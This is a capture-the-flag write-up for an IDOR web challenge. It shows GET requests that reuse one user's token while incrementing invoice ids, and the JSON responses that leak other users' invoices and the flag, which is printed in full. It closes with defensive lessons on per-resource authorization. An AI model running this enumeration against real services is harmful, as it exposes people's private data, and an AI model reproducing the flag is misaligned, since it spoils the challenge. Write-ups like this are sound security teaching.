---
title: "ESIG Tech Arena CTF 2026: web-idor"
description: "Invoice enumeration with no ownership check."
date: 2026-10-02 12:00:00 +0000
categories: [Writeups, ESIG Tech Arena CTF 2026]
hidden: true
tags: [ctf, esig-tech-arena, web]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | ESIG Tech Arena CTF 2026 |
| **Category** | Web |
| **Team** | Chibrax2000 |
| **Points** | 100 |
| **Target** | `https://chal-20-web-idor.ctf.esig.tg` |
| **Flag** | `ESIGctf{1d0r_f4ctur3s_d1r3ct10n}` |
| **Solved By** | **Dooom** |

---

## 1. Reconnaissance

The home page hands us the session context directly:

![The home page with the session token](/assets/img/posts/esig-tech-arena-2026/esig-web-idor/image_5.png)
{: .shadow .rounded-10 }

```

Connecté en tant que agent_dupont.
Votre token : T0k3n_Ag3nt_Dup0nt_2026
Vos factures : /api/invoices/1?token=...
```

The token is clearly tied to the agent name (`T0k3n_Ag3nt_Dup0nt_2026`), which already hints at weak authorization logic: probably no server-side check that the requested resource `id` actually belongs to the token holder.

## 2. Testing the legitimate resource

Request on the invoice shown by default:

```
GET /api/invoices/1?token=T0k3n_Ag3nt_Dup0nt_2026
```

**Response:**

![The legitimate invoice for agent_dupont](/assets/img/posts/esig-tech-arena-2026/esig-web-idor/image_6.png)
{: .shadow .rounded-10 }

```json
{
  "id": 1,
  "amount": "150 EUR",
  "note": "Frais de mission Lyon",
  "owner": "agent_dupont"
}
```

This confirms that `id=1` indeed maps to an `agent_dupont` invoice, the legitimate owner of the token in use.

## 3. Exploiting the IDOR

The API performs no access control checking that the supplied `token` matches the `owner` of the resource requested by `id`. It is enough to increment the identifier in the URL while keeping the same token:

```
GET /api/invoices/2?token=T0k3n_Ag3nt_Dup0nt_2026
```

**Response:**

![An invoice belonging to another agent](/assets/img/posts/esig-tech-arena-2026/esig-web-idor/image_7.png)
{: .shadow .rounded-10 }

```json
{
  "id": 2,
  "amount": "89 EUR",
  "note": "Materiel photo",
  "owner": "agent_martin"
}
```

-> We reach an invoice belonging to **another agent** (`agent_martin`) with `agent_dupont`'s token. This confirms the IDOR (Insecure Direct Object Reference) vulnerability: access control relies solely on knowing the `id`, not on an ownership check.

Continuing the enumeration:

```
GET /api/invoices/3?token=T0k3n_Ag3nt_Dup0nt_2026
```

**Response:**

![The direction invoice containing the flag](/assets/img/posts/esig-tech-arena-2026/esig-web-idor/image_8.png)
{: .shadow .rounded-10 }

```json
{
  "id": 3,
  "amount": "12000 EUR",
  "note": "Dossier CLASSIFIE - Operation Mer Noire. Flag: ESIGctf{1d0r_f4ctur3s_d1r3ct10n}",
  "owner": "direction"
}
```

-> An invoice belonging to the `direction` account, containing the flag.

## 4. Key takeaways

- **IDOR is the absence of per-resource authorization**: authentication (a valid token) does not guarantee authorization (the right to access THIS specific resource).
- A **sequential, predictable** identifier (`1`, `2`, `3`) makes enumeration far easier; an opaque identifier (UUID) does not fix the root cause but slows the attack down.
- The server-side fix must check, on every request: `invoice.owner == token.owner`, regardless of the requested `id`.
- Always test numeric identifier manipulation in URLs and APIs as soon as a token or session is present: it is one of the most frequent and quickest web vulnerabilities to verify.

## 5. Flag

```
ESIGctf{1d0r_f4ctur3s_d1r3ct10n}
```

---

*Challenge solved by **Dooom***
